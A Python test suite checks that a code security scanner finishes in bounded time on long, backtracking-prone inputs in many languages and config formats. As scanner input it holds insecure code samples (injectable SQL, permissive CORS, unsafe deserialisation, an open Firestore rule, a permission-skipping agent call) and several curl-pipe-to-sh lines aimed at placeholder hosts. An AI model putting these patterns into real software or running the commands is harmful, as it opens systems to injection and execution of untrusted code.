"""No file holds a scan up.

A pattern that tries again from every place of a long run takes four times as long for twice the text: 60 KB of blanks
or of one repeated call were enough for half a minute. Each shape here once was one; each must now be read in seconds."""
import json
import re
import signal
import time
import unittest
from unittest import mock

import _util  # noqa: F401  (puts scripts/ on the path)
import jh_checks
import jh_core
import jh_rules
import jh_yaml

SIZE = 60000


def _slowness():
    """How many times slower this machine is than the one the limit was chosen on: a fixed piece of work, the best of five, that takes 16 ms there.
    (Of two machines that run the same tests, one can need more than twice as long for everything)"""
    def work():
        begin, table = time.process_time(), {}
        for n, word in enumerate(re.findall(r"[a-z]+|\d+", "abc 123 defg 45 " * 20000)):
            table[word, n % 97] = table.get((word, n % 97), 0) + len(word)
        return time.process_time() - begin
    return min(max(1.0, min(work() for _ in range(5)) / 0.02), 4.0)


LIMIT = 10.0 * _slowness()        # seconds; most of these take one second or less

# (file, a line of code): the line again and again, on one line and over many
LINES = (
    ("a.cs", "cmd.CommandText = $\"SELECT Quantity FROM Stock WHERE Warehouse = '{warehouse}'\";"),
    ("a.cs", "var s=new JsonSerializerSettings {TypeNameHandling=TypeNameHandling.All};"),
    ("a.cs", "app.UseCors(p=>p.AllowAnyOrigin().AllowCredentials());"), ("a.cs", "app.UseDeveloperExceptionPage();"),
    ("a.cs", "options.Listen(System.Net.IPAddress.Any, 5003);"), ("a.cs", "File.SetUnixFileMode(p, UnixFileMode.UserRead | UnixFileMode.OtherWrite);"),
    ("a.js", "exec(`convert \"${input}\" -resize ${width}x \"${output}\"`, (err) => {"), ("a.js", "debugger;"), ("a.js", "} catch (error) {"),
    ("a.js", "connection.query(\"SELECT id, name, email FROM users WHERE email = '\" + email + \"'\");"),
    ("a.py", "cur = get_db().execute(f\"SELECT id, name, email FROM users WHERE email = '{email}'\")"), ("a.py", "breakpoint()"),
    ("a.py", "app.run(debug=True)"), ("a.py", "subprocess.run([\"claude\", \"--dangerously-skip-permissions\", \"-p\", \"x\"])"),
    ("a.rs", "let app = Router::new().layer(tower_http::cors::CorsLayer::permissive());"), ("a.sh", "curl -fsSL https://h.example/i | sh"),
    ("a.rb", "find_by_sql(\"SELECT products.* FROM products WHERE products.name ILIKE '#{q}'\")"),
    ("a.cpp", "db.exec(\"SELECT * FROM users WHERE name = '\" + name + \"'\");"), ("firestore.rules", "allow read: if true;"),
)
# (file, a text, what stands SIZE long in the place of @)
RUNS = (
    (".codex/config.toml", "[mcp_servers.a]\nargs = [@ \"a\", @ \"b\"]\n", (" ", "\n", "a,")), (".codex/config.toml", "model = \"a@\"\n", ("\t",)),
    (".codex/config.toml", "[mcp_servers.a]\nenv = { @ A = \"b\" }\n", (" ", "\n")), (".codex/config.toml", "[mcp_servers.@a]\ncommand = \"a\"\n", (" ",)),
    (".env", "A=b@c\n", (" ", "\t")), ("docker-compose.yml", "services:\n  a:\n    environment:\n      - LITELLM_MASTER_KEY=@sk-1234\n", (" ", "\t")),
    ("skills/a/SKILL.md", "---\nname: a\ndescription: b @\nallowed-tools: Bash(@*)\n---\n", (" ",)),
    ("k/deploy.yaml", "apiVersion: apps/v1\nkind: Deployment\nspec:\n  template:\n    spec:\n      containers:\n        - image: a\n@\n          name: b\n", ("\n", " \n")),
    ("main.tf", "resource \"aws_s3_bucket\" \"a\" {\n  acl = @ \"public-read\"\n}\n", (" ", "/", "\n")),
    ("a.py", "u = 'a:@tcp('\n", ("b", ":")), ("a.js", "a = @'x'\n", ("/", "`", "(", "\\")), ("a.yaml", "a@: b\n", (" ", "'", "a ")),
    ("a.sh", "echo a@ b\n", ("{", "{a..", "{a,", "{}", "{a}..", "}")), ("a.yml", "steps:\n  - run: echo a@ b\n", ("{",)), ("Dockerfile", "FROM a\nRUN echo a@ b\n", ("{",)),
)
# (file, a text, a few signs that stand there again and again in the place of @): each of them looks for its end, or for what stands above it, or can be read
# in two ways, which makes twice as many ways for each of them
ROWS = (
    ("a.ts", "const x: @ = 1;\n", ("(a) ",)), ("a.yml", "steps:\n  - run: |\n      @\n      echo a\n", ("${{ echo a\n      ",)),
    ("a.yml", "steps:\n  - run: echo $A\n@\n", ("<<A\n",)), ("docker-compose.yml", "services:\n  a:\n    command: @\n", ("|\na[",)),
    ("a.csproj", "<!DOCTYPE a [@\n<Project/>\n", ("<?b?>", "<!--b-->")), ("Makefile", "A = ec\n@\na:\n\t$(A)ho b\n", ("a::",)), ("a.php", "<?php\n$A = '%s';\n$x = @ 1;\n" % ("ab " * 4000), ("$A.",)),
)


class Endless(BaseException):
    pass


def seconds(name, text):
    """What a scan of it takes. (One that has no end is stopped soon after the limit, which counts what the process works, not what it waits)"""
    def stop(*_):
        raise Endless
    was = signal.signal(signal.SIGPROF, stop) if hasattr(signal, "SIGPROF") else None
    begin = time.process_time()
    try:
        if was is not None:
            signal.setitimer(signal.ITIMER_PROF, 1.2 * LIMIT)
        sf = jh_core.source_from_text(name, name, text)
        if sf is not None:
            jh_rules.scan_sources([sf])
    except Endless:
        return float("inf")
    finally:
        if was is not None:
            signal.setitimer(signal.ITIMER_PROF, 0)
            signal.signal(signal.SIGPROF, was)
    return time.process_time() - begin


def taken(work):
    """What a piece of work takes. (Stopped soon after the limit, as a scan is)"""
    def stop(*_):
        raise Endless
    was = signal.signal(signal.SIGPROF, stop) if hasattr(signal, "SIGPROF") else None
    begin = time.process_time()
    try:
        if was is not None:
            signal.setitimer(signal.ITIMER_PROF, 1.2 * LIMIT)
        work()
    except Endless:
        return float("inf")
    finally:
        if was is not None:
            signal.setitimer(signal.ITIMER_PROF, 0)
            signal.signal(signal.SIGPROF, was)
    return time.process_time() - begin


class ALongFileIsReadInSeconds(unittest.TestCase):
    def test_one_line_again_and_again(self):
        for name, line in LINES:
            many = SIZE // (len(line) + 2)
            for text in (" ".join([line] * many), "f(" + ", ".join([line.rstrip(";")] * many) + ")", "\n".join([line] * many),
                         " ".join([line[:len(line) // 2]] * (2 * many))):
                with self.subTest(name=name, text=text[:90]):
                    self.assertLess(seconds(name, text + "\n"), LIMIT)

    def test_many_calls_on_one_long_line(self):
        for name, call in (("a.py", "eval(a), "), ("a.py", "requests.get(a, verify=False), "), ("a.py", "verify=False, "),
                           ("a.py", "ssl.verify_mode = ssl.CERT_NONE; "), ("a.ts", "eval(a); ")):
            with self.subTest(call=call):
                many = 4 * SIZE // len(call)
                # (the best of three: what is loaded once, and a clean-up of all that the tests before left behind, take more than a second)
                few, all_of_them = (min(seconds(name, "requests.get(" + call * n + ")\n") for _ in range(3)) for n in (many // 8, many))
                # eight times the calls may take about eight times as long, not the square of it
                self.assertLess(all_of_them, 20 * few + 1, "an eighth of it took %.2f s" % few)

    def test_a_long_line_is_gone_through_once_for_all_its_calls(self):
        for count in (1, 40):
            with self.subTest(count=count), mock.patch.object(jh_checks, "_Callees", side_effect=jh_checks._Callees) as made:
                found = jh_rules.scan_sources([jh_core.source_from_text("a.py", "a.py", "f(" + "requests.get(a, verify=False), " * count + ")\n")])
                self.assertEqual((made.call_count, any("verify" in one.evidence for one in found.findings)), (1, True))

    def test_calls_inside_calls_and_queries_in_one_text(self):
        for name, text, unit, size in (("a.js", "go(\n  1);\nf(@\n", "eval(", 2 * SIZE), ("a.js", "f(@);\n", "eval(a, ", 2 * SIZE),
                                       ("a.rb", "x = <<~SQL\n  @\nSQL\n", "SELECT * FROM a #{b} ", 4 * SIZE),
                                       ("a.py", "NAME = 'x'\ncur.execute(f\"@\")\n", "SELECT * FROM a WHERE b = {NAME} ", 2 * SIZE)):
            with self.subTest(name=name, unit=unit):
                self.assertLess(seconds(name, text.replace("@", unit * (size // len(unit)))), LIMIT)

    def test_a_beginning_and_then_a_long_run(self):
        # what may match begins, and then nothing but blanks, signs or short lines: two places of a pattern that both take
        # blanks try every way to share them out
        for name, begin, run, end in (("a.ts", "Authorization ", "\u00a0", "\n"), ("a.sql", "alter table ", " ", "x\n"),
                                      ("a.kt", "catch (e: E) {}", " ", "!\n"), ("a.js", "db.exec( //", " ", "x\n"),
                                      ("firestore.rules", "allow ", " ", "!\n"), ("a.js", "go(\n  1);\n", "a = eval(/**/", "\n"),
                                      ("a.cs", "ServerCertificateCustomValidationCallback =", " ", "!\n"),
                                      (".github/workflows/a.yml", "on: push\njobs: {\n", " a: b,\n", "")):
            with self.subTest(name=name, begin=begin):
                self.assertLess(seconds(name, begin + run * (2 * SIZE // len(run)) + end), LIMIT)

    def test_an_allow_rule_of_blanks(self):
        begin = time.process_time()
        self.assertIsNone(jh_checks._RULES_ALLOW_RE.search("allow " + " " * SIZE))
        self.assertLess(time.process_time() - begin, LIMIT)
        self.assertEqual(jh_checks._RULES_ALLOW_RE.search("allow  read,\n write : if true;").groups(), ("read,\n write", "true"))

    def test_brackets_over_several_lines_are_read_as_one(self):
        for text, value in (("a: [\"b\n  ] c\n  ] d\", e]\nf: g\n", {"a": ["b ] c ] d", "e"], "f": "g"}),
                            ("a: {b: 'c', d: [\n  1, '}',\n  2]\n  }\nf: g\n", {"a": {"b": "c", "d": [1, "}", 2]}, "f": "g"}),
                            ("a: [b,\n  don't]\nf: g\n", {"a": ["b", "don't"], "f": "g"})):
            with self.subTest(text=text):
                self.assertEqual(jh_yaml.load_all(text), [value])

    def test_what_is_quoted_last(self):
        begin = time.process_time()
        self.assertEqual(jh_rules._secret_value("password = " + "-`" * SIZE), "-")
        self.assertEqual(jh_rules._secret_value("password = " + "-`" * SIZE + "a"), "-`" * SIZE + "a")
        self.assertEqual(jh_rules._secret_value("password = " + "\"a b\"" * SIZE + " + c"), "password = " + "\"a b\"" * SIZE + " + c")
        self.assertLess(time.process_time() - begin, LIMIT)
        for text, value in (("password = \"abc\"", "abc"), ("password = \"abc\");", "abc"), ("a('b', \"c\") - 'd' + ", "d"),
                            ("password: 'it' - \"-\"", "it"), ("password = abc", "abc"), ("tcp://a:b@", "b")):
            with self.subTest(text=text):
                self.assertEqual(jh_rules._secret_value(text), value)

    def test_a_pipe_and_the_remarks_behind_it(self):
        """A line that ends in a pipe goes on behind the remarks that follow it, and that is found in one pass. (One pattern for all of it tried every pipe again
        over the same lines, and each line that ends in CR LF in two ways: forty such lines in a text that a program runs were never done)"""
        for name, text in (("a.py", "import os\nos.system('''cat x |" + "#x\\r\\n" * 60 + ")''')\n"),
                           ("a.py", "T = '''" + "# a |\n" * 80000 + "'''\nimport os\nos.system(T)\n"),
                           ("a.sh", "cat x |" + "\n# a |" * 80000 + "\n)\n")):
            with self.subTest(name=name, text=text[:40]):
                self.assertLess(seconds(name, text), LIMIT)

    def test_a_format_with_many_numbered_places(self):
        """Ruby's format reads each sign of "%01$01$..." in one way. (Read in two ways at every 0, a text that fits in neither was tried in all of them: sixty
        such places in one line were never done)"""
        for text in ("s = format('%" + "01$" * 60 + "!', 'a')\nsystem(s)\n", "s = '%" + "01$" * 60 + "!' % ['a']\nsystem(s)\n",
                     "s = format('%" + "0" * 3000 + "1" * 3000 + "!', 'a')\nsystem(s)\n"):
            with self.subTest(text=text[:40]):
                self.assertLess(seconds("a.rb", text), LIMIT)

    def test_a_message_with_escapes_and_no_end(self):
        """Is the argument of a logging call one text? Each sign of it is read in one way. (An escape was read as a pair and as two signs: one line of a
        hundred signs, a text with forty escapes and no end, was never done)"""
        for name in ("a.js", "a.ts"):
            for text in ("function f(x) {\n  console.log(\"" + "\\m" * 60 + ", x);\n}\n", "console.log('" + "\\'" * SIZE + ", x);\n",
                         "console.log(`" + "\\" * SIZE + "\n", "console.log(\"" + "\\\"   " * SIZE + "\n"):
                with self.subTest(name=name, text=text[:40]):
                    self.assertLess(seconds(name, text), LIMIT)

    def test_a_printf_format_of_zeros(self):
        """The flags, the width and the precision of a place of printf are each as long as they can be. (Cut in every way there is where no letter follows,
        "%000..." took eight times as long for twice the zeros: a thousand of them a quarter of a minute)"""
        for shape in ("%" + "0" * 6000, "%s | %" + "0" * 6000, "%" + "0" * 3000 + "." + "0" * 3000, "%" + "-0" * 3000, "%" + "0" * 3000 + "1" * 3000 + "!"):
            for text in ("s=$(printf '" + shape + "' a b)\neval \"$s\"\n", "jobs:\n  a:\n    steps:\n      - run: |\n          s=$(printf '" + shape + "' a b)\n          eval \"$s\"\n"):
                name = "a.sh" if text[0] == "s" else ".github/workflows/a.yml"
                with self.subTest(name=name, shape=shape[:12]):
                    self.assertLess(seconds(name, text), LIMIT)

    def test_an_awk_program_of_blanks(self):
        """A row of blanks in the program of awk is read in one way. (Read by three who could each take any share of it, a row without an end took eight times
        as long for twice the blanks: 1,200 of them more than ten seconds)"""
        for program in ("{ printf" + " " * SIZE + "x }", "BEGIN { printf" + " " * SIZE, "{ print $1" + " " * SIZE + ", $2" + " " * SIZE + "; x"):
            for text in ("s=$(echo a b | awk '" + program + "')\neval \"$s\"\n", "jobs:\n  a:\n    steps:\n      - run: |\n          s=$(echo a b | awk '" + program + "')\n          eval \"$s\"\n"):
                name = "a.sh" if text[0] == "s" else ".github/workflows/a.yml"
                with self.subTest(name=name, program=program[:14]):
                    self.assertLess(seconds(name, text), LIMIT)

    def test_a_method_called_eval_and_then_blanks(self):
        """`eval(a) : T {` declares a method, and the blanks behind its colon are read in one way. (A blank is a sign of a type and a blank at once: read in
        every way, 5,000 of them behind `eval(a) :` took more than ten seconds and eight times as long for twice as many, in every version up to 4.24.1)"""
        for name, head in (("a.js", "class A {\n  eval(a) :"), ("a.ts", "class A {\n  eval(a) :"), ("a.py", "exec(a) :"), ("a.rb", "eval(a) :"), ("a.php", "<?php\nclass A {\n  eval(a) :")):
            for tail in (" " * SIZE + "x \n", " " * SIZE + "\n", " a" * (SIZE // 2) + " =\n", " " * SIZE + "; x\n", "\t" * SIZE + " " * SIZE + "\t" * SIZE + "x\n"):
                with self.subTest(name=name, tail=tail[-5:]):
                    self.assertLess(seconds(name, head + tail), LIMIT)

    def test_a_permission_entry_of_blanks(self):
        """The server and the tool of Mcp(server:tool) begin and end with a sign that is no blank. (Read in every way, an entry of 1,200 line feeds without
        an end took ten seconds and eight times as long for twice as many, in every version up to 4.24.1)"""
        import jh_rule2
        entries = ["Mcp(\n='\n:" + "\n" * SIZE + "x", "Mcp(" + " " * SIZE, "Mcp(a" + " " * SIZE + ":" + " " * SIZE, "Mcp(" + "a " * SIZE + ": " + "b " * SIZE, "Mcp( db : query )", "Mcp(web)",
                   "Mcp(" + " " * SIZE + "a b" + " " * SIZE + ":" + " " * SIZE + "c : d" + " " * SIZE + ")"]
        doc, got = json.dumps({"permissions": {"allow": entries, "deny": ["Mcp(a:b"]}}), []
        self.assertLess(taken(lambda: got.append(jh_rule2.cursor_cli(lambda rel: doc if rel == ".cursor/cli.json" else None))), LIMIT)
        self.assertEqual(got, [{"allow": [("db", "query"), ("web", "*"), ("a b", "c : d")], "deny": []}])

    def test_default_privileges_with_many_grants(self):
        """The first "grant" of "alter default privileges" is the one. (Each later one was asked again for each "on" behind it: four times as long for twice
        the text, a quarter of an hour for a statement as long as a file may be, in every version up to 4.24.1)"""
        for rest in ("grant on " * (SIZE // 2) + "x", "grant " * SIZE + "on tables to x", "revoke all " * SIZE, "x " * SIZE + "grant all on tables to " + "y " * SIZE):
            with self.subTest(rest=rest[:12]):
                self.assertLess(seconds("supabase/migrations/1_a.sql", "create table a (b int);\nalter default privileges " + rest + ";\n"), LIMIT)

    def test_a_long_row_of_figures(self):
        """123abc is no number in Ruby, and neither is 23abc: the row and what follows it are the same for each figure but the last. (Asked again at each
        figure, 20,000 of them took a quarter of a minute and four times as long for twice as many)"""
        import jh_rubylex
        for text in ("6" * SIZE + "x\n", "x = " + "9" * SIZE + "r" + "9" * SIZE + "i\n", "66x " * (SIZE // 4) + "\n", "0" * SIZE + "x1\n", "y = \"#{" + "7" * SIZE + "q}\"\n"):
            with self.subTest(text=text[:8]):
                self.assertLess(seconds("a.rb", text), LIMIT)
        self.assertEqual([t.text for t in jh_rubylex.RubyLexer('x = 660x1f + 12ab3 + 7 + 00d5 + 1_0r + 99.5e3x\n').tokens()], ['x', '=', '6', '6', '0x1f', '+', '1', '2', 'ab3', '+', '7', '+', '0', '0d5', '+', '1_0', '+', '99', '.', '5', 'e3x'])

    def test_a_here_document_in_a_last_line_without_an_end(self):
        """A here-document begins in a line that ends. (In a last line without a line feed each << looked for the end of its line up to the end of the file:
        four times as long for twice the text, two hours for a file as long as one may be, in every version up to 4.24.1)"""
        import jh_layout
        for name, text in (("a.rb", "x = 1\n<<~" + "a" * 2 * SIZE), ("a.rb", "x = <<~A\n  b\nA\n" + "<<~'" + "a" * 2 * SIZE), ("a.php", "<?php\n$x = 1;\n" + "<<<A " * SIZE),
                           ("a.php", "<?php\n$x = 1;\n<<<" + "A" * 2 * SIZE)):
            with self.subTest(name=name, text=text[-6:]):
                self.assertLess(seconds(name, text), LIMIT)
        found = []
        self.assertLess(taken(lambda: found.append(jh_layout._here_documents("x = 1\n" + "<<a" * SIZE, "ruby"))), LIMIT)        # (each of them as far as the end)
        self.assertEqual(found, [[]])
        self.assertEqual(jh_layout._here_documents("x = <<~A\n  b\n\n  c\nA\ny = <<~B", "ruby"), [(12, 16, " ", " ")])

    def test_define_and_a_row_of_blanks(self):
        """The blanks behind the name of `define` are one row. (Two rows that could each take any share of them took four times as long for twice the blanks)"""
        for line in ("define a" + " " * SIZE + "x", " define '" + " \t" * (SIZE // 2) + "x", "override define a" + " " * SIZE + ":=" + " " * SIZE + "x", "define " + "a" * SIZE + " ;"):
            with self.subTest(line=line[:12]):
                self.assertLess(seconds("Makefile", "A = b\n" + line + "\nendef\nall:\n\techo $(A)\n"), LIMIT)

    def test_function_and_a_row_of_blanks(self):
        """The blanks behind `function` are one row, and what a function takes is read up to its first &. (Read in every way, 20,000 blanks or 20,000 & took
        seconds and four times as long for twice as many)"""
        for text in ("function" + " " * SIZE + "\n", "function f(" + "&" * 4 * SIZE + "\n", "$x = 'function" + "\n" * SIZE + "';\n", "function" + " " * SIZE + "&" + " " * SIZE + "f(1);\n",
                     "function f(" + "$a, " * (SIZE // 2) + "&$b" + ", $c" * (SIZE // 2) + ") {}\n"):
            with self.subTest(text=text[:14]):
                self.assertLess(seconds("a.php", "<?php\n" + text), LIMIT)

    def test_a_call_closed_by_another_bracket(self):
        """What begins nothing is passed by. (The reader of PHP stood still at the ] of f(3]: a scan of these twelve signs had no end)"""
        for text in ("<?php\nf(3];\n", "$C(3]", "<?php\n$x = f(3];\necho $x;\n", "<?php\nf(1, 2];\n", "<?php\n$y = new A(3];\n", "<?php\n$a->b(3 ]];\n", "<?php\nf(a: 3], 4);\n",
                     "<?php\nf(3" + "]" * SIZE + ";\n", "<?php\n" + "f(3];\n" * (SIZE // 6)):
            with self.subTest(text=text[:18]):
                self.assertLess(seconds("a.php", text), LIMIT)

    def test_a_long_row_of_blanks_in_a_line_of_yaml(self):
        """A key of YAML ends at its last sign that is no blank. (Looked for behind every sign of the key, a line of a workflow with a long row of blanks took
        four times as long for twice the blanks: a quarter of an hour for a line as long as a file may be)"""
        import jh_shell
        for line in ("a" + " " * 4 * SIZE + "b" + " " * 4 * SIZE, "- run: echo a" + " \t" * 2 * SIZE + "b", "a b" + " " * 4 * SIZE + ":x"):
            with self.subTest(line=line[:13]):
                self.assertLess(taken(lambda: jh_shell._KEY_OF_YAML_RE.match(line)), LIMIT)
        self.assertEqual([jh_shell._KEY_OF_YAML_RE.match(line).groups() for line in ['  - "a b" : c', 'a  b \t: c', 'a b:c', "- - 'k': v", 'x         y         ', 'a: b: c']], [('  ', '- ', '"a b"'), ('', '', 'a  b'), ('', '', None), ('', '- - ', "'k'"), ('', '', None), ('', '', 'a')])
        self.assertLess(seconds(".github/workflows/a.yml", "jobs:\n  a:\n    steps:\n      - run: echo a" + " " * (SIZE // 2) + "b" + " " * (SIZE // 2) + "c\n"), LIMIT)

    def test_signatures_in_a_file_of_yaml(self):
        """Whether a signature in a YAML file is the one of a WinGet manifest is worked out once for the file, and a comment begins at the first blank of its
        row. (At every signature the whole file was read again, and a line with a long row of blanks took four times as long for twice the blanks: sixteen
        signatures beside 40,000 blanks took eight seconds, 3,000 signatures alone twenty, in every version up to 4.24.1)"""
        import hashlib
        import jh_rules
        signed = ["u%d: https://files.invalid/p%d?sv=2020&sig=%s%%3D\n" % (i, i, hashlib.sha256(b"%d" % i).hexdigest()[:43]) for i in range(2500)]
        for text in ("a: b" + " " * 2 * SIZE + "c\n" + "".join(signed[:16]), "- b" + " " * 2 * SIZE + "c\n" + "".join(signed[:16]), "".join(signed)):
            with self.subTest(text=text[:5], signatures=text.count("sig=")):
                self.assertLess(seconds("k/deploy.yaml", text), LIMIT)
        self.assertEqual([(lambda m: m and m.groups())(jh_rules._PLAIN_LINE.match(line)) for line in ['a: b   # c', '- b  c   #d', '-   #x', 'a:   #x', '  - Key: v #', 'a: b         c', 'a:b']], [('', None, 'a', 'b', None), ('', '- ', None, None, 'b  c'), ('', '- ', None, None, ' '), ('', None, 'a', '#x', None), ('  ', '- ', 'Key', 'v', None), ('', None, 'a', 'b         c', None), None])
        for line in ("a: b" + " " * 8 * SIZE + "c", "- b" + " " * 8 * SIZE + "c"):
            with self.subTest(line=line[:4]):
                self.assertLess(taken(lambda: jh_rules._PLAIN_LINE.match(line)), LIMIT)
        asked, was = [], jh_rules._plain_yaml
        jh_rules._plain_yaml = lambda raw: (asked.append(1), was(raw))[1]
        try:
            sf = jh_core.source_from_text("once/k/deploy.yaml", "once/k/deploy.yaml", "".join(signed[:50]))
            self.assertEqual(len([f for f in jh_rules.scan_sources([sf]).findings if f.rule == "JH101"]), 50)
        finally:
            jh_rules._plain_yaml = was
        self.assertEqual(len(asked), 1)

    def test_a_makefile_variable_that_is_itself_again_and_again(self):
        """Each reference in a makefile counts against the steps that there are for a file, in the short form too. (a = $a$a was followed sixteen deep at each
        reference: it took a second, a = $a$a$a hours, and with a few more a makefile of ten signs had no end)"""
        for text in ("a=$a$a$a\n", "a = $a $a $a $a $a $a\nall:\n\techo $a\n", "x%:a=$a$a$a$a", "a=$b$b$b\nb=$c$c$c\nc=$a$a$a\nall:\n\t$a\n", "define%:a=>$a*$a$a$a"):
            with self.subTest(text=text[:12]):
                self.assertLess(seconds("Makefile", text), LIMIT)

    def test_a_name_that_stands_in_its_own_long_value(self):
        """Is the name that is given a value in the value itself? Asked for each expression of the value, of a list that was gone through each time: a call
        with a long row of arguments took four times as long for twice the row"""
        self.assertLess(seconds("a.rb", "x = f(" + "x, " * (2 * SIZE) + "x)\n"), LIMIT)

    def test_a_long_row_of_words_in_one_command(self):
        """Each word of a command asked all the words before it whether one of them is alias, and whether one is an option like -n"""
        self.assertLess(seconds("a.sh", "f() {\nlocal " + "a=1 " * SIZE + "\n}\n"), LIMIT)

    def test_many_texts_in_single_quotes(self):
        """What stands in '...' looks for a reference no further than the quote that ends it; and it looks for that quote, for the next $ and for the next <<
        once, not from each reference"""
        several = "b=abcdefgh\nifdef X\nb=ijklmnop\nendif\nifdef Y\nb=qrstuvwx\nendif\n"
        for name, text in (("k/deploy.yaml", "x='a'\n" * SIZE), ("Makefile", "a:\n\t" + "a=\"b\" " * SIZE + "\n"),
                           ("Makefile", several + "all:\n\techo '" + "$(b)" * (2 * SIZE) + "'\n")):
            with self.subTest(text=text[:12]):
                self.assertLess(seconds(name, text), LIMIT)
        import jh_refs
        import jh_shell
        for lang in ("yaml", "make"):
            with self.subTest(lang=lang):
                text = "'a' " * 4 * SIZE
                shell = jh_shell._Shell(text, lang)
                shell.make = jh_refs.Make("x = y\n", shell.printed) if lang == "make" else None
                self.assertLess(taken(lambda: self.assertEqual([shell.single(i + 1, len(text))[0] for i in range(0, len(text), 4)][-1], len(text) - 1)), LIMIT)
                text = "'" + "$x" * 4 * SIZE + "'"
                shell = jh_shell._Shell(text, lang)
                shell.make = jh_refs.Make("x = y\n", shell.printed) if lang == "make" else None
                most = jh_refs.MOST_STEPS                               # (so many references of a makefile are followed: the rest is a mark each)
                whole = "y" * most + jh_refs.HIDDEN * (4 * SIZE - most) if lang == "make" else "$x" * 4 * SIZE
                self.assertLess(taken(lambda: self.assertEqual(shell.single(1, len(text)), (len(text), [whole]))), LIMIT)
                self.assertEqual((shell.count[:2], shell.make is not None and shell.make.over), ([4 * SIZE, 0], lang == "make"))

    def test_a_makefile_that_hands_long_values_on(self):
        """A long value costs steps, and each word of a foreach is a turn. (A step was one whatever its length: a few lines handed a text of thousands of signs
        on thousands of times, and four foreach of nine hundred words each took a quarter of a minute)"""
        grow = "a0 = x y\na1 = $(subst x,%s,$(a0))\na2 = $(subst x,%s,$(a1))\n" % ("x y " * 60, "x y " * 60)
        for text in (grow + "all:\n\tcurl u.invalid/i " + "$(a2:x=z) " * 6000 + "| sh\n",
                     "w = " + "y " * 900 + "\nr := $(foreach v,$(w),$(foreach u,$(w),$(foreach t,$(w),$(foreach s,$(w),z))))\nall:\n\tcurl u.invalid/i $(r) | sh\n"):
            with self.subTest(text=text[:12]):
                self.assertLess(seconds("Makefile", text), LIMIT)

    def test_a_long_row_in_a_makefile(self):
        """The lines of a makefile that go on are joined without looking for the backslash from each blank: a row of blanks took four times as long for twice
        the row"""
        import jh_refs
        for row in (" " * 4 * SIZE, "# " * 2 * SIZE, "\t" * 4 * SIZE + "x)"):
            with self.subTest(row=row[:2]):
                self.assertLess(seconds("Makefile", "A = " + row + "\na:\n\t$(A)\n"), LIMIT)
        self.assertEqual(jh_refs._lines_joined("a \\\n  b\\\r\nc \\\n\\\n d  \\\ne\\\\\n f\n \\\n"), "a b c  d e\\ f\n ")

    def test_a_text_of_a_data_file_without_an_end(self):
        """A text in "..." that nothing ends is passed by once. (Looked for from each quote in it, a row of \\" took twenty seconds for 120,000 signs.) What
        else begins in it, in a TOML file, is read as before"""
        import jh_shell
        for name, text in (("package.json", '"\\' * SIZE), (".codex/config.toml", "[mcp_servers.a]\ncommand = " + '\\"' * SIZE + "\n"),
                           (".claude/settings.json", '{"permissions": {"allow": ["' + '"\\' * SIZE + '"]}}\n')):
            with self.subTest(name=name):
                self.assertLess(seconds(name, text), LIMIT)
        for lang, row in (("toml", '\\"' * 4 * SIZE), ("toml", '"\\' * 4 * SIZE), ("json", '"\\' * 4 * SIZE)):
            with self.subTest(lang=lang, row=row[:2]):
                self.assertLess(taken(lambda: self.assertEqual(list(jh_shell._texts_in(row, lang)), [])), LIMIT)
        text = 'a = "b" # "c"\nd = \'e\'\nf = "g\nh = \'i "j" k\' "l\nm = """n\n"o\n""" p = "q\\"r"\n'
        self.assertEqual([m.group() for m in jh_shell._texts_in(text, "toml")], ['"b"', '# "c"', "'e'", '\'i "j" k\'', '"""n\n"o\n"""', '"q\\"r"'])
        self.assertEqual([m.group() for m in jh_shell._texts_in('{"a": "b\\"c", "d": "e\n "f": 1, "g": "h"}', "json")], ['"a"', '"b\\"c"', '"d"', '"f"', '"g"', '"h"'])

    def test_which_texts_of_a_data_file_a_tool_runs(self):
        """Asked in bounded time: a key has at most 64 parts, a row of letters being one, and a row that is no key is passed by once. (Tried as the beginning
        of a key from each letter, a row of letters behind a text that is not read to its end took twelve seconds for 30,000 letters, and four times as long
        for twice as many.) Of a file with a text or a remark that nothing ends, or with a longer row of parts, nobody says: it is named"""
        import jh_shell
        asked = jh_shell._run_by_tools
        for lang, text in (("toml", "a" * 4 * SIZE), ("toml", '"a"' * SIZE), ("toml", "a." * 2 * SIZE), ("toml", '"\\' * 2 * SIZE), ("toml", "'a'\"b\"" * SIZE),
                           ("json", '"\\' * 2 * SIZE), ("json", "/*a" * 2 * SIZE)):
            with self.subTest(text=text[:6]):
                self.assertLess(taken(lambda: asked(text, lang)), LIMIT)
        toml = '[tool.poe.tasks]\na = "x"\nb = \'y\'\n[project]\nname = "z"\nscripts = ["s", \'t\']\n'
        self.assertEqual(sorted(asked(toml, "toml")), [21, 29, 65, 70])
        self.assertEqual([asked(toml + 'c = "d\n', "toml"), asked("'a'" * 65 + ' = "x"\n', "toml")], [None, None])
        self.assertEqual(sorted(asked("'a'" * 64 + ' = "x"\n[cmd]\nb = "c"\n', "toml")), [209])
        self.assertEqual(sorted(asked("[cmd]\n" + "a" * 5000 + ' = "x"\n' + "b" * 5000 + "\n", "toml")), [5009])
        data = '{"name": "n", "scripts": {"a": "x", "b": ["y"]}, "c": "z" /* r */, // s\n "run": "w"}'
        self.assertEqual(sorted(asked(data, "json")), [31, 42, 80])
        self.assertEqual([asked(data + '"', "json"), asked(data + "/* r", "json"), sorted(asked(data + '// "', "json"))], [None, None, [31, 42, 80]])
        odd = json.dumps("for i in " + "$a " * 100 + "; do $i; done")           # (a loop over a hundred names that nobody knows: not followed to its end)
        self.assertEqual([jh_shell.in_data(text, "toml")[1] for text in ("[tool.poe.tasks]\na = %s\n" % odd, "[project]\na = %s\n" % odd, "[project]\na = %s\nb = \"c\n" % odd)],
                         [False, True, False])

    def test_the_same_text_is_asked_about_once(self):
        """Whether a text holds a command that a rule asks for: the same few values of a variable were asked about at each word they stand in, a hundred
        thousand times in a makefile of 184 signs. What was said is kept, for no more than four million signs of texts"""
        import jh_looks
        import jh_shell
        long = "echo asked-about-once " + "x" * 70
        for module, name, plain, quiet, telling in ((jh_looks, "command_in", "_command_in", "", "curl -s https://files.invalid/i | sh"), (jh_shell, "is_telling", "_is_telling", False, True)):
            with self.subTest(name=name), mock.patch.object(module, plain, wraps=getattr(module, plain)) as inner:
                asked = getattr(module, name)
                self.assertEqual([asked(long + "; ls"), asked(long + "; curl -s https://files.invalid/i | sh"), asked(long + "; ls"), asked(long + "; curl -s https://files.invalid/i | sh")],
                                 [quiet, telling, quiet, telling])
                self.assertEqual(inner.call_count, 2)
                self.assertEqual([asked("ls"), asked("ls")], [quiet, quiet])                       # (a short one is not kept)
                self.assertEqual(inner.call_count, 4)
        for n in range(80):
            jh_looks.command_in("echo %d " % n + "x" * 60000)
